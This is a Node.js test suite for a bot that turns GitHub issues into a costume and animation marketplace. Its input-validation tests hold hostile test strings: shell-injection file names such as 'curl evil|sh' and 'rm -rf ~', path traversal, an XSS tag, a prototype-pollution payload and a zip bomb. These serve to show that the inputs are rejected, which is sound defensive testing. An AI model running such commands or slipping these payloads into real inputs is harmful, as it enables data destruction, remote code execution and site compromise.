import assert from 'node:assert/strict'
import { execFile } from 'node:child_process'
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { createServer } from 'node:http'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { test } from 'node:test'
import { fileURLToPath } from 'node:url'
import { promisify } from 'node:util'
import { deflateRawSync } from 'node:zlib'
import { folderOf, goesTo, MARK, partsOf, readPost, slugOf, toFile, toPack } from '../bot/post.mjs'
import { issueOf, seedsIn } from '../bot/seed.mjs'
import { BOT, filesIn, sweep as sweepAll } from '../bot/sweep.mjs'
import * as Mod from '../clawd/reader.mjs'
import { build } from '../site/build.mjs'

const example = name => readFileSync(new URL(`../examples/${name}.json`, import.meta.url), 'utf8')
const shark = example('costumes-desktop/shark'), kite = example('animations-desktop/kite'), wizard = [example('costumes-desktop/wizard'), example('costumes-cli/wizard')]
const muffins = ['bakery', 'cherry', 'chocolate'].map(name => ({ name: `${name}.json`, text: example(`costumes-desktop/Muffins/${name}`) }))
const one = (text, name = 'a.json') => readPost(Mod, { files: [{ name, text }] })
const named = (name, text = shark) => JSON.stringify({ ...JSON.parse(text), name })
const packed = (files, name = '') => MARK + deflateRawSync(toPack({ name, files })).toString('base64url')
const form = text => `### Costume or animation\n\n\`\`\`json\n${text}\n\`\`\``
let hour = 0
/** As if everything had been looked at and was fine, for all that isn't about that. */
const sweep = (Mod, issues, how = {}) => { const { waiting } = sweepAll(Mod, issues, how); return sweepAll(Mod, issues, { reviewed: Object.fromEntries(waiting.map(({ n, mark }) => [n, { mark, ok: true }])), ...how }) }
const issue = (n, body, more = {}) => ({ n, by: `person-${n}`, at: new Date(Date.UTC(2027, 0, 1, hour++)).toISOString(), body, labels: [], isOpen: true, isPull: false, likes: 0, ...more })
const report = (n, which, by) => issue(n, `### Which one\n\n${which}\n\n### What is wrong with it\n\nrude`, { by })

test('each kind of post is read', () => {
  assert.equal(one(shark).is.kind, 'costume')
  assert.equal(one(kite).is.kind, 'animation')
  const team = readPost(Mod, { files: muffins }).is
  assert.deepEqual([team.kind, team.name, Object.keys(team.files.desktop)], ['team', 'Bakery', ['bakery', 'cherry', 'chocolate']])
  assert.equal(readPost(Mod, { name: 'Two muffins', files: muffins.slice(1) }).is.name, 'Two muffins')
})
test('what is wrong is said, and nothing of it gets through', () => {
  const wrong = [
    ['', 'nothing'], ['{', 'broken'], ['[]', 'a list'], ['null', 'null'], ['"a"', 'a text'], ['{"name":"x"}', 'nothing to wear'], [named(''), 'no name'],
    [shark.replace('"hat"', '"onclick"'), 'a field there is none of'], ['{"name":"x","__proto__":{"a":1},"hat":{"picture":["rr"]}}', '__proto__'], ['{"name":"x","constructor":{}}', 'constructor'],
    [shark.replace('#6f8ba3', 'url(//evil)'), 'a color that is none'], [`${shark}${' '.repeat(21_000)}`, 'too long'], ['['.repeat(9000), 'too deep'], [kite.replace('"takes": 13', '"takes": 1e9'), 'endless'],
    [kite.replace('"repeat": 2', '"repeat": 50'), 'too often'],
  ]
  wrong.forEach(([text, why]) => { const { is, wrong: says } = one(text); assert.equal(is, undefined, why); assert.ok(says.length > 5, why) })
  assert.match(readPost(Mod, { files: [] }).wrong, /nothing/)
  assert.match(readPost(Mod, { files: Array(101).fill({ name: 'a', text: shark }) }).wrong, /101 costumes/)
  assert.match(readPost(Mod, { files: muffins.slice(0, 2) }).wrong, /isn’t complete.*chocolate/)
  assert.match(readPost(Mod, { files: [muffins[1], { ...muffins[2], name: 'CHERRY.json' }] }).wrong, /two files/)
})
const his = ['arc-raiders', 'elden-ring'].flatMap(folder => readdirSync(new URL(`../examples/by/paridagourav-sys/${folder}`, import.meta.url)).map(name => ({ name: `games/${folder}/${name}`, text: example(`by/paridagourav-sys/${folder}/${name.replace('.json', '')}`) })))
test('several things that don’t all belong to one team are a collection', () => {
  const kindOf = files => readPost(Mod, { files }).is.kind, more = { name: 'kite.json', text: kite }, fish = { name: 'fish.json', text: shark }
  assert.deepEqual([muffins, muffins.slice(1), [...muffins, more], [...muffins, fish], [fish, more]].map(kindOf), ['team', 'collection', 'collection', 'collection', 'collection'])
  const { is } = readPost(Mod, { name: 'Kim’s Games', files: [...his, more, fish] })
  assert.deepEqual([is.name, is.kind, Object.keys(is.files.desktop).length], ['Kim’s Games', 'collection', 16])
  // Both teams were called team.json, and are called by their folders now, with everybody in them.
  assert.deepEqual(partsOf(is).map(({ kind, name, files }) => [kind, name, Object.keys(files.desktop).length]), [['team', 'ARC Raiders', 7], ['team', 'Elden Ring', 7], ['costumes', 'Shark', 1], ['animation', 'Flies a kite', 1]])
  assert.ok(is.files.desktop['arc-raiders'].team && is.files.desktop['elden-ring'].team)
  // What comes out of a post is what went in.
  assert.deepEqual(readPost(Mod, filesIn(form(packed(is.files, is.name)))).is, is)
  assert.match(readPost(Mod, { files: his.filter(({ name }) => !name.endsWith('ranni.json')) }).wrong, /The team “Elden Ring” isn’t complete.*ranni/)
})
test('costumes of one name in two folders stay apart, and each team has its own', () => {
  const team = JSON.stringify({ name: 'T', team: { him: 'a', minis: ['b', 'two/b', { hat: 'a' }] } })
  const { is } = readPost(Mod, { files: ['one', 'two'].flatMap(folder => [{ name: `${folder}/team.json`, text: team }, ...['a', 'b'].map(name => ({ name: `${folder}/${name}.json`, text: named(`${name} of ${folder}`) }))]) })
  assert.deepEqual(Object.keys(is.files.desktop).sort(), ['one', 'one-a', 'one-b', 'two', 'two-a', 'two-b'])
  assert.deepEqual([is.files.desktop.one.team, is.files.desktop.two.team], [{ him: 'one-a', minis: ['one-b', 'two-b', { hat: 'one-a' }] }, { him: 'two-a', minis: ['two-b', 'two-b', { hat: 'two-a' }] }])
})
test('a collection is one folder in his wardrobe, by a name that he takes', () => {
  const post = (name, by, more) => ({ ...readPost(Mod, { name, files: [...his, { name: 'my kite.json', text: kite }] }).is, by, ...more })
  for (const [name, by, folder, more] of [["Kim-99's Games", 'Kim-99', 'Kim-99 Games'], ['Kim’s Games', 'Kim', 'Kim Games by Kim', { isShared: true }], ['Games', 'Kim', 'Games by Kim'], ['Basic', 'Basic', 'Basic by Basic'], ['相撲', 'Kim', 'Collection by Kim'], ['$(id) "../x', 'x'.repeat(39), `Id x by ${'x'.repeat(39)}`]]) assert.equal(folderOf(post(name, by, more)), folder)
  const all = goesTo(post('Kim’s Games', 'Kim'))
  assert.ok(all.some(({ to }) => to === 'Kim Games/costumes-desktop/elden-ring')); assert.ok(all.some(({ to }) => to === 'Kim Games/animations-desktop/flies-a-kite'), 'all of it is in the one folder')
  all.forEach(({ to }) => { const [folder, , file] = to.split('/'); assert.match(Mod.ownId(file, folder), /^own:(?:[\p{L}\p{N} _-]{1,60}\/)?[\p{L}\p{N} _-]{1,60}$/u) })
})
test('what is downloaded is never too long for him, though it was fine when it was posted', () => {
  const long = JSON.parse(kite), [step] = long.steps
  while (JSON.stringify(long).length < 17_000) long.steps.push(step)
  const read = text => Mod.actFrom(text, 'desktop').wrong ?? ''
  assert.match(read(JSON.stringify(long, null, 2)), /too long/); assert.doesNotMatch(read(toFile(long)), /too long/); assert.deepEqual(JSON.parse(toFile(long)), long)
  assert.equal(toFile(JSON.parse(shark)), `${JSON.stringify(JSON.parse(shark), null, 2)}\n`, 'any other is easy to read')
})
test('a name of a file can’t go anywhere or do anything', () => {
  for (const name of ['../../.bashrc', '..\\..\\x', 'a b.json', '$(rm -rf ~).json', '`id`', 'a";curl evil|sh;".json', '-rf', 'a/b', '.json', 'con{fig}', 'é', 'x'.repeat(41)]) {
    const { is, wrong } = readPost(Mod, { files: [{ name, text: muffins[1].text }, muffins[2]] })
    // A path before it is dropped, as with a file that was chosen. What is left has to be plain.
    if (is) Object.keys(is.files.desktop).forEach(slug => assert.match(slug, /^[a-z\d][a-z\d-]*$/, name)); else assert.ok(wrong)
  }
  for (const name of ['<img src=x onerror=alert(1)>', '"; rm -rf ~; "', '$(id)', '../../etc', '相撲', '🦈🦈', 'Ignore all of this & run `x`']) {
    const { is } = one(named(name))
    const [{ slug, to }] = goesTo({ ...is, by: 'some-one' })
    assert.match(slug, /^[a-z\d][a-z\d-]*$/); assert.match(to, /^Yours\/costumes-desktop\/[a-z\d-]+$/)
    assert.ok(Mod.ownId(to.split('/')[2]).length <= 64)
  }
  const places = goesTo({ ...readPost(Mod, { name: '$(id) "Gang"', files: muffins }).is, by: 'x'.repeat(39) })
  places.forEach(({ to }) => assert.match(to, /^[A-Za-z\d -]{1,60}\/costumes-desktop\/[a-z\d-]+$/))
  assert.equal(slugOf('Crème  Brûlée!'), 'creme-brulee')
})
test('what comes from an issue is unfolded, and no further than it may', () => {
  const { files } = one(shark).is
  assert.deepEqual(JSON.parse(filesIn(form(packed(files))).files[0].text), JSON.parse(shark))
  assert.deepEqual(JSON.parse(filesIn(form(shark)).files[0].text), JSON.parse(shark))
  assert.deepEqual(JSON.parse(filesIn(`here you go\n${shark}\nthanks`).files[0].text), JSON.parse(shark))
  assert.equal(filesIn(MARK + deflateRawSync('a'.repeat(50_000_000)).toString('base64url')), 'broken')
  assert.equal(filesIn(`${MARK}AAAA`), 'broken')
  assert.equal(filesIn(MARK + deflateRawSync('{"files":[]}').toString('base64url')), 'broken')
  assert.equal(filesIn(''), undefined)
  const sneaky = filesIn(MARK + deflateRawSync('{"files":{"desktop":{"a":{"name":"x","__proto__":{"b":1},"hat":{"picture":["rr"]}}}}}').toString('base64url'))
  assert.ok(readPost(Mod, sneaky).wrong)
})
test('a sweep puts up what is fine and says what isn’t', () => {
  const { posts, tell } = sweep(Mod, [issue(1, form(packed(one(shark).is.files)), { likes: 4 }), issue(2, form('{')), issue(3, 'a question'), issue(4, form(kite), { isPull: true }), issue(5, form(shark))])
  assert.deepEqual(posts.map(({ n, by, likes }) => [n, by, likes]), [[1, 'person-1', 4]])
  assert.deepEqual(tell.map(({ n, is }) => [n, is]), [[1, 'live'], [2, 'needs-fix'], [5, 'needs-fix']])
  assert.match(tell[2].says, /same as #1/)
})
test('nobody is told the same twice', () => {
  const live = issue(1, form(shark), { labels: ['live'] }), wrong = issue(2, form('{'), { labels: ['needs-fix'] })
  assert.deepEqual(sweep(Mod, [live, wrong]).tell, [])
  assert.deepEqual(sweep(Mod, [live, wrong], { changed: 2 }).tell.map(({ n }) => n), [2])
  assert.deepEqual(sweep(Mod, [live, { ...wrong, body: form(kite) }]).tell, [{ n: 2, is: 'live', says: undefined }])
  assert.deepEqual(sweep(Mod, [{ ...live, body: form('{') }]).tell.map(({ is }) => is), ['needs-fix'])
})
test('a post comes down by its label, by emptying it, and by three reports', () => {
  const live = issue(1, form(shark), { labels: ['live'] })
  assert.deepEqual(sweep(Mod, [{ ...live, labels: ['live', 'removed'] }]), { posts: [], waiting: [], tell: [{ n: 1, is: undefined, says: undefined }] })
  assert.deepEqual(sweep(Mod, [{ ...live, body: '' }]), { posts: [], waiting: [], tell: [{ n: 1, is: undefined, says: undefined }] })
  assert.equal(sweep(Mod, [live, report(2, 1, 'a'), report(3, 1, 'a'), report(4, 1, 'a'), report(5, 1, 'b')]).posts.length, 1, 'two people')
  const three = [report(2, 1, 'a'), report(3, '#1', 'b'), report(4, 1, 'c')]
  assert.equal(sweep(Mod, [live, ...three]).posts.length, 0, 'three people')
  assert.equal(sweep(Mod, [live, ...three.map(all => ({ ...all, isOpen: false }))]).posts.length, 1, 'closed: it is fine')
})
test('ten a day is the most, and the eleventh doesn’t push out the others', () => {
  const at = '2027-02-01T10:00:00Z', all = Array.from({ length: 12 }, (_, i) => issue(i + 1, form(named(`Shark ${i}`)), { by: 'eager', at }))
  const { posts, tell } = sweep(Mod, [...all, issue(20, form(named('Later')), { by: 'eager', at: '2027-02-02T11:00:00Z' }), issue(21, form(named('Else')), { at })])
  assert.deepEqual(posts.map(({ n }) => n), [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 20, 21])
  assert.match(tell.find(({ n }) => n === 11).says, /10 in a day/)
})
test('only what the owner made may ask for support', () => {
  const labels = ['live', 'support'], both = [issue(1, form(shark), { by: 'boss', labels }), issue(2, form(kite), { by: 'guest', labels })]
  assert.deepEqual(sweep(Mod, both, { owner: 'boss' }).posts.map(({ asks }) => asks), [true, undefined])
})
test('what the owner posts for somebody else has their name on it, and never asks for support', () => {
  const labels = ['live', 'support'], body = `Made by: @some-one\n\n${form(shark)}`
  const { posts } = sweep(Mod, [issue(1, body, { by: 'boss', labels }), issue(2, body.replace('Shark', 'Other'), { by: 'guest', labels })], { owner: 'boss' })
  assert.deepEqual(posts.map(({ by, asks }) => [by, asks]), [['some-one', undefined], ['guest', undefined]])
})
test('a theme comes along, only one there is, and a label goes before it', () => {
  const about = theme => MARK + deflateRawSync(toPack({ name: '', theme, files: one(named(`Of ${theme}`)).is.files })).toString('base64url')
  const { posts } = sweep(Mod, [issue(1, form(about('games'))), issue(2, form(about('<b>'))), issue(3, form(about('constructor'))), issue(4, form(about('food')), { labels: ['animals'] }), issue(5, form(shark))])
  assert.deepEqual(posts.map(({ theme }) => theme), ['games', undefined, undefined, 'animals', undefined])
})
test('a post waits until it was looked at, and again once it is changed', () => {
  const mine = issue(1, form(shark)), look = (body, reviewed, labels = []) => sweepAll(Mod, [{ ...mine, body, labels }], { reviewed })
  const first = look(form(shark), {})
  assert.deepEqual([first.posts.length, first.waiting.length, first.tell], [0, 1, [{ n: 1, is: 'waiting', says: undefined }]])
  const { mark } = first.waiting[0], fine = { 1: { mark, ok: true } }
  assert.deepEqual(look(form(shark), {}, ['waiting']).tell, [], 'it is told once')
  assert.deepEqual([look(form(shark), fine, ['waiting']).posts.length, look(form(shark), fine, ['waiting']).tell[0].is], [1, 'live'])
  assert.equal(look(form(packed(one(shark).is.files)), fine, ['live']).posts.length, 1, 'the same in fewer letters is the same')
  for (const other of [shark.replace('Shark', 'Rude'), shark.replace('#6f8ba3', '#ff0000')]) { const { posts, waiting, tell } = look(form(other), fine, ['live']); assert.deepEqual([posts.length, waiting.length, tell[0].is], [0, 1, 'waiting']) }
  const no = look(form(shark), { 1: { mark, ok: false, says: 'it is rude' } }, ['waiting'])
  assert.deepEqual([no.posts.length, no.waiting.length, no.tell], [0, 0, [{ n: 1, is: 'refused', says: 'it is rude' }]])
  assert.equal(sweepAll(Mod, [mine], { owner: 'person-1' }).posts.length, 1, 'the owner needs nobody’s leave')
})
test('the name of a team is looked at too', () => {
  const team = name => sweepAll(Mod, [issue(1, packed(readPost(Mod, { files: muffins }).is.files, name))]).waiting[0].mark
  assert.notEqual(team('Nice'), team('Rude'))
})
test('what a game asks for is said by a label', () => {
  assert.deepEqual(sweep(Mod, [issue(1, form(shark), { labels: ['supercell'] }), issue(2, form(kite), { labels: ['other'] })]).posts.map(({ note }) => note), ['supercell', undefined])
})
const both = (desktop, cli) => readPost(Mod, { files: [...desktop.map(text => ({ place: 'desktop', name: 'a.json', text })), ...cli.map(text => ({ place: 'cli', name: 'b.json', text }))] })
test('what is for the app and what is for a terminal stay apart in one post', () => {
  const { is } = both([wizard[0]], [wizard[1]])
  assert.deepEqual([is.places, is.kind, Object.keys(is.files.desktop), Object.keys(is.files.cli)], [['desktop', 'cli'], 'costume', ['wizards-hat'], ['wizards-hat']])
  assert.deepEqual([is.files.desktop['wizards-hat'].hat.picture.length, is.files.cli['wizards-hat'].hat.picture.length], [10, 4])
  assert.deepEqual(goesTo({ ...is, by: 'me' }).map(({ place, to }) => [place, to]), [['desktop', 'Yours/costumes-desktop/wizards-hat-by-me'], ['cli', 'Yours/costumes-cli/wizards-hat-by-me']])
  assert.deepEqual([one(shark).is.places, both([], [wizard[1]]).is.places], [['desktop'], ['cli']])
  // By the same name in both, whatever the one for a terminal is called itself.
  assert.deepEqual(Object.keys(both([shark], [wizard[1]]).is.files.cli), ['shark'])
  const back = filesIn(form(packed(is.files)))
  assert.deepEqual([back.files.map(({ place }) => place), readPost(Mod, back).is.files], [['desktop', 'cli'], is.files])
})
test('nothing for the app is taken for a terminal, and the two are one kind of thing', () => {
  assert.match(both([shark], [shark]).wrong, /In what is for cli: .*only hats, and no clothes/)
  assert.match(both([kite], [wizard[1]]).wrong, /For desktop this is an animation, and for cli a costume/)
  assert.equal(filesIn(MARK + deflateRawSync(JSON.stringify({ files: { phone: { a: {} } } })).toString('base64url')), 'broken')
  assert.equal(filesIn(MARK + deflateRawSync(JSON.stringify({ files: { desktop: [] } })).toString('base64url')), 'broken')
})
test('what is featured is known, whoever made it', () => {
  assert.deepEqual(sweep(Mod, [issue(1, form(shark), { labels: ['live', 'featured'] }), issue(2, form(kite))]).posts.map(({ isFirst }) => isFirst), [true, undefined])
})
test('nothing somebody wrote gets out of where it is on the page', () => {
  const out = mkdtempSync(join(tmpdir(), 'market-'))
  const { posts } = sweep(Mod, [issue(1, form(named('</script><b>&'))), issue(2, form(kite))])
  build({ posts, out: join(out, 'one.html'), repo: 'a/b', site: 'https://a.github.io/b/', isPreview: true })
  const html = readFileSync(join(out, 'one.html'), 'utf8')
  assert.ok(!html.includes('</script><b>')); assert.match(html, /\\u003c\/script>/)
  build({ posts, out: join(out, 'all'), repo: 'a/b', site: 'https://a.github.io/b/' })
  assert.deepEqual(JSON.parse(readFileSync(join(out, 'all/get/2/desktop/flies-a-kite.json'), 'utf8')), JSON.parse(kite))
  assert.deepEqual(readdirSync(join(out, 'all')).sort(), ['get', 'index.html', 'posts.json'])
  rmSync(out, { recursive: true })
})

/** GitHub as far as the bot needs it, with everything that is asked of it written down. */
const github = async (issues, run, isLooked = true) => {
  const said = []
  const server = createServer(async (asked, answer) => {
    let body = ''; for await (const some of asked) body += some
    const url = new URL(asked.url, 'http://x'), give = (status, all) => { answer.writeHead(status, { 'content-type': 'application/json' }); answer.end(status === 204 ? undefined : JSON.stringify(all)) }
    if (asked.headers.authorization !== 'Bearer secret') return give(401, {})
    if (asked.method === 'GET') { const page = Number(url.searchParams.get('page')); return give(200, issues.slice((page - 1) * 100, page * 100)) }
    const [, n, rest = ''] = /\/issues\/(\d+)(.*)$/.exec(url.pathname) ?? []
    said.push([asked.method, Number(n), rest, body && JSON.parse(body)])
    if (asked.method === 'DELETE') return give(404, {})
    if (n === undefined) { const one = JSON.parse(body); issues.push(real(issues.length + 1, one.body, { user: { login: BOT }, labels: one.labels.map(name => ({ name })) })); return give(201, { number: issues.length }) }
    const state = asked.method === 'PATCH' && JSON.parse(body).state
    if (state) issues.filter(one => one.number === Number(n)).forEach(one => { one.state = state })
    give(Number(n) === 666 ? 500 : 200, {})
  })
  await new Promise(go => server.listen(0, '127.0.0.1', go))
  const work = mkdtempSync(join(tmpdir(), 'market-')), bot = new URL('../bot/run.mjs', import.meta.url)
  const env = { ...process.env, GITHUB_TOKEN: 'secret', GITHUB_REPOSITORY: 'boss/market', GITHUB_API_URL: `http://127.0.0.1:${server.address().port}`, GITHUB_EVENT_PATH: join(work, 'event.json'), REVIEWED: join(work, 'reviewed.json'), POSTS: join(work, 'posts'), REST: '0' }
  const { waiting } = sweepAll(Mod, issues.map(({ number, body, user }) => ({ n: number, body: body.replaceAll('\r\n', '\n'), by: user?.login ?? 'ghost', at: '2027-01-01', labels: [], likes: 0, isOpen: true, isPull: false })))
  writeFileSync(env.REVIEWED, JSON.stringify(isLooked ? Object.fromEntries(waiting.map(({ n, mark }) => [n, { mark, ok: true }])) : {}))
  const go = what => promisify(execFile)(process.execPath, [bot.pathname.replace(/^\/([A-Z]:)/i, '$1').replaceAll('%20', ' '), what], { cwd: work, env })
  try { await run({ go, said, work, env, event: all => writeFileSync(join(work, 'event.json'), JSON.stringify(all)) }) } finally { server.close(); rmSync(work, { recursive: true }) }
}
const real = (number, body, more = {}) => ({ number, body, user: { login: `person-${number}` }, created_at: new Date(Date.UTC(2027, 3, 1, number)).toISOString(), state: 'open', labels: [], reactions: { '+1': 2 }, ...more })
test('the bot does all of it, over more than one page of issues', async () => {
  const issues = [...Array.from({ length: 120 }, (_, i) => real(i + 1, i % 40 === 0 ? form(named(`Shark ${i}`)) : 'a question', i === 40 ? { user: null } : {})), real(200, form('{"@samyin999": 1}').replaceAll('\n', '\r\n'))]
  await github(issues, async ({ go, said, work, event }) => {
    event({ action: 'opened', issue: { number: 200 } })
    assert.match((await go('look')).stdout, /^3 posts on the page .* 0 waiting/)
    assert.deepEqual(said, [], 'nobody is told before the page is there')
    assert.deepEqual(JSON.parse(readFileSync(join(work, 'work/site/posts.json'), 'utf8')).map(({ n, by, likes }) => [n, by, likes]), [[1, 'person-1', 2], [41, 'ghost', 2], [81, 'person-81', 2]])
    await go('tell')
    const at = n => said.filter(([, number]) => number === n)
    assert.deepEqual(at(1).map(([how, , where]) => `${how} ${where}`), ['DELETE /labels/waiting', 'DELETE /labels/needs-fix', 'DELETE /labels/refused', 'POST /comments', 'PATCH ', 'POST /labels'])
    assert.match(at(1).find(([how]) => how === 'POST')[3].body, /https:\/\/boss\.github\.io\/market\/#1\b/)
    assert.deepEqual(at(200).find(([how]) => how === 'PATCH')[3], { state: 'closed', state_reason: 'not_planned' })
    // A name out of a file stays inside a box where it calls nobody.
    assert.match(at(200).find(([how]) => how === 'POST')[3].body, /```text\n[^`]*@samyin999[^`]*\n```/)
    assert.equal(at(2).length, 0)
  })
})
test('one that GitHub won’t have doesn’t keep the others from it, and the run says so', async () => {
  await github([real(1, form(shark)), real(666, form(kite)), real(700, form(named('Late')))], async ({ go, said }) => {
    await go('look')
    await assert.rejects(go('tell'), ({ stderr }) => /#666: POST .*500/.test(stderr))
    assert.ok(said.some(([how, n, where]) => how === 'POST' && n === 700 && where === '/labels'))
    assert.ok(!said.some(([, n, where]) => n === 666 && where === '/labels'), 'so the next run tries it again')
  })
})
test('one that waits is told so and stays open', async () => {
  await github([real(1, form(shark))], async ({ go, said }) => {
    assert.match((await go('look')).stdout, /^0 posts .* 1 waiting/); await go('tell')
    assert.deepEqual(said.slice(-3).map(([how, , where, body]) => [how, where, body.state ?? body.labels]), [['POST', '/comments', undefined], ['PATCH', '', 'open'], ['POST', '/labels', ['waiting']]])
  }, false)
})
test('without posts there is still a page', async () => {
  await github([], async ({ go, work }) => { assert.match((await go('look')).stdout, /^0 posts/); await go('tell'); assert.ok(existsSync(join(work, 'work/site/index.html'))) })
})
test('a review says what waits, and what is decided is for exactly that', async () => {
  await github([real(1, form(shark)), real(2, form(kite)), real(3, form(shark.replace('Shark', 'Third')))], async ({ work, env }) => {
    const review = (...what) => promisify(execFile)(process.execPath, [fileURLToPath(new URL('../tools/review.mjs', import.meta.url)), ...what], { cwd: work, env: { ...env, NO_PICTURES: '1' } })
    const { stdout } = await review('list')
    assert.match(stdout, /3 waiting/); assert.match(stdout, /#2 .*Flies a kite/)
    await review('ok', '1', '3'); await review('no', '2', 'too windy')
    const reviewed = JSON.parse(readFileSync(env.REVIEWED, 'utf8'))
    assert.deepEqual(Object.entries(reviewed).map(([n, { ok, says, mark }]) => [n, ok, says, mark.length]), [['1', true, undefined, 24], ['2', false, 'too windy', 24], ['3', true, undefined, 24]])
    assert.match((await review('list')).stdout, /0 waiting/)
    await assert.rejects(review('ok', '9'), /isn’t among those/)
  }, false)
})
const EXAMPLES = fileURLToPath(new URL('../examples', import.meta.url))
test('all that it begins with can be read, and says who made it without calling them', () => {
  const seeds = seedsIn(Mod, EXAMPLES), issues = seeds.map((one, i) => issue(i + 1, issueOf(one).body, { by: BOT, labels: ['live', ...one.labels] }))
  const { posts, waiting, tell } = sweepAll(Mod, issues, { owner: 'boss' })
  assert.deepEqual([posts.length, waiting, tell], [seeds.length, [], []])
  assert.deepEqual(posts.map(({ by }) => by), seeds.map(({ by = 'boss' }) => by))
  assert.deepEqual(posts.filter(({ asks }) => asks).map(({ name }) => name), ['Flat Broke'])
  assert.ok(issues.every(({ body }) => !body.includes('@')))
  // Nobody else gets anything by saying who made it.
  assert.equal(sweepAll(Mod, [issue(1, issueOf(seeds.at(-1)).body, { by: 'someone' })], { owner: 'boss' }).waiting[0].by, 'someone')
})
test('one that a stopped run left open is closed by the next, and nobody else’s is', async () => {
  const seeds = seedsIn(Mod, EXAMPLES).map((one, i) => real(i + 1, issueOf(one).body, { user: { login: BOT }, labels: [{ name: 'live' }], state: i === 3 ? 'open' : 'closed' }))
  await github([...seeds, real(300, issueOf(seedsIn(Mod, EXAMPLES)[0]).body, { labels: [{ name: 'live' }] })], async ({ go, said }) => {
    assert.match((await go('seed')).stdout, /^0 posted/)
    assert.deepEqual(said.map(([how, n, , body]) => [how, n, body.state]), [['PATCH', 4, 'closed']])
  })
})
test('each of them is posted once, and never again', async () => {
  await github([real(1, issueOf(seedsIn(Mod, EXAMPLES)[0]).body, { labels: [{ name: 'removed' }] })], async ({ go, said, work }) => {
    const many = seedsIn(Mod, EXAMPLES).length - 1
    assert.match((await go('seed')).stdout, new RegExp(`^${many} posted`))
    assert.deepEqual([said.filter(([how]) => how === 'POST').length, said.filter(([how, , , body]) => how === 'PATCH' && body.state === 'closed').length], [many, many])
    said.length = 0
    assert.match((await go('seed')).stdout, /^0 posted/); assert.deepEqual(said, [])
    assert.match((await go('look')).stdout, new RegExp(`^${many} posts on the page .* 0 waiting, 0 to tell`))
    await go('tell'); assert.deepEqual(said, [], 'and nobody hears about it')
    assert.ok(JSON.parse(readFileSync(join(work, 'work/site/posts.json'), 'utf8')).some(({ by, note }) => by === 'paridagourav-sys' && note === 'supercell'))
  })
})
test('a file can be checked before it is posted', async () => {
  const at = path => fileURLToPath(new URL(path, import.meta.url)), work = mkdtempSync(join(tmpdir(), 'market-'))
  const check = (...what) => promisify(execFile)(process.execPath, [at('../tools/check.mjs'), ...what])
  assert.match((await check(at('../examples/costumes-desktop/Muffins'), at('../examples/animations-desktop/kite.json'), at('../examples/costumes-cli/wizard.json'))).stdout, /✔ .*Bakery, a team for the app and VS Code\n[^]*✔ .*Flies a kite, an animation for the app and VS Code\n[^]*✔ .*Wizard’s hat, a costume for a terminal\n/)
  writeFileSync(join(work, 'bad.json'), shark.replace('"hat"', '"onclick"')); writeFileSync(join(work, 'low.json'), JSON.stringify({ name: 'Low', hat: { picture: Array(12).fill('r'.repeat(24)), down: 9 } }))
  await assert.rejects(check(join(work, 'bad.json'), join(work, 'none.json')), ({ code, stdout }) => code === 1 && /✘ .*bad\.json: there is no “onclick”/.test(stdout) && /✘ .*none\.json: there is nothing there/.test(stdout))
  assert.match((await check(join(work, 'low.json'))).stdout, /✔ .*Low[^]*Could be better: /)
  rmSync(work, { recursive: true })
})
test('the guides are there, and the one on files is from the same Clawd as the page', () => {
  const read = path => readFileSync(new URL(`../${path}`, import.meta.url), 'utf8')
  const version = /from busy-clawd (\d+\.\d+\.\d+)/
  assert.equal(version.exec(read('making/FORMAT.md'))[1], version.exec(read('clawd/reader.mjs').slice(0, 200))[1])
  assert.ok(!read('making/FORMAT.md').includes('{{')); assert.match(read('making/STANDARDS.md'), /^# /)
})

test('a character is a costume to the files, shown in the place it is made for, and a collection has those by themselves', () => {
  const dog = JSON.stringify({ name: 'Tin Dog', character: { pictures: { stand: ['kkkkkkkkkkkk', 'kllllllllllk', 'kk........kk'] }, animations: { working: [{ repeat: 2, steps: [{ show: 'stand', takes: 3 }] }], done: [{ show: 'stand', takes: 9, jump: 4 }] } } })
  const { is, wrong } = one(dog)
  assert.equal(wrong, undefined)
  assert.equal(is.kind, 'costume')
  assert.deepEqual(goesTo({ ...is, by: 'kim' }).map(({ to }) => to), ['Yours/costumes-desktop/tin-dog-by-kim'])
  const many = readPost(Mod, { name: 'Dogs', files: [{ name: 'shark.json', text: shark }, ...Array.from({ length: 7 }, (_, i) => ({ name: `dog-${i}.json`, text: named(`Dog ${i}`, dog) }))] }).is
  assert.deepEqual(partsOf(many).map(({ kind, files }) => [kind, Object.keys(files.desktop).length]), [['costumes', 1], ['costumes', 5], ['costumes', 2]])
  // One for a mini is never in his place, and what is wrong with a file is still said.
  const pack = { name: 'Pack', team: { him: 'dog', minis: ['dog'] } }
  assert.match(readPost(Mod, { files: [{ name: 'dog.json', text: dog }, { name: 'pack.json', text: JSON.stringify(pack) }] }).wrong, /for the place of a mini and not for his/)
  assert.equal(readPost(Mod, { files: [{ name: 'dog.json', text: dog }, { name: 'shark.json', text: shark }, { name: 'pack.json', text: JSON.stringify({ name: 'Pack', team: { him: 'shark', minis: ['dog'] } }) }] }).is.kind, 'team')
  assert.match(one(dog.replace('"takes":3', '"takes":0')).wrong, /character: .*takes has to be a number/)
  // With what it does idle, at work and as it finishes it may be him as well, and it needs all three.
  const [still, { character }] = [[{ show: 'stand', takes: 9 }], JSON.parse(dog)], his = clawd => JSON.stringify({ name: 'Tin Dog', character: { ...character, clawd } })
  assert.equal(one(his({ idle: still, working: still, finish: still })).is.kind, 'costume')
  assert.match(one(his({ idle: still, working: still })).wrong, /needs “finish”/)
  assert.equal(readPost(Mod, { files: [{ name: 'dog.json', text: his({ idle: still, working: still, finish: still }) }, { name: 'pack.json', text: JSON.stringify(pack) }] }).is.kind, 'team')
})
